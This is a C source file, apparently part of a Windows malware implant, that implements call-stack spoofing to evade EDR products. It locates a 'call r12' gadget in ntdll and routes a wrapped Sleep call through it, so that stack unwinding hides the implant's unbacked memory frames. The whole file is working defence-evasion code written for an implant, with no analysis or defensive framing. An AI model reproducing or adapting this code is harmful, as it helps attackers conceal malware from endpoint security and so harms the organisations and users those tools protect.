/**
 * Call-stack spoofing for indirect/API calls.
 *
 * EDRs unwind the call stack of frequently-hooked functions (e.g. Sleep) to
 * find the caller. By planting a "call r12" gadget from ntdll as the return
 * address, the stack unwinds through a legitimate module before reaching our
 * trampoline, hiding the implant's non-backed RX/RW frame.
 */

#include "callstack.h"
#include <string.h>

static PVOID g_pGadget = NULL;

// Scan executable sections of a module for a byte pattern.
static PVOID FindGadget(PBYTE pModule, const BYTE* pPattern, SIZE_T nPatternLen) {
    if (!pModule || !pPattern || nPatternLen == 0) return NULL;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pModule;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pModule + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
    for (INT i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (!(pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;

        PBYTE   pBase = pModule + pSec[i].VirtualAddress;
        SIZE_T  nSize = pSec[i].Misc.VirtualSize;
        if (nSize < nPatternLen) continue;

        for (SIZE_T j = 0; j <= nSize - nPatternLen; j++) {
            if (!memcmp(pBase + j, pPattern, nPatternLen)) {
                return (PVOID)(pBase + j);
            }
        }
    }
    return NULL;
}

BOOL InitCallStackSpoofing(VOID) {
    if (g_pGadget) return TRUE;

    PBYTE pNtdll = (PBYTE)GetModuleHandleA("ntdll.dll");
    if (!pNtdll) return FALSE;

    // "call r12" = 41 FF D4
    BYTE gadget[] = { 0x41, 0xFF, 0xD4 };
    g_pGadget = FindGadget(pNtdll, gadget, sizeof(gadget));
    qSpoofGadget = g_pGadget;   // enables spoofed stacks in RunSyscall
    return g_pGadget != NULL;
}

VOID SpoofedSleep(DWORD dwMs) {
    if (!InitCallStackSpoofing()) {
        Sleep(dwMs);
        return;
    }

    Patch((PVOID)Sleep, 1, g_pGadget, (PVOID)(ULONG_PTR)dwMs);
}
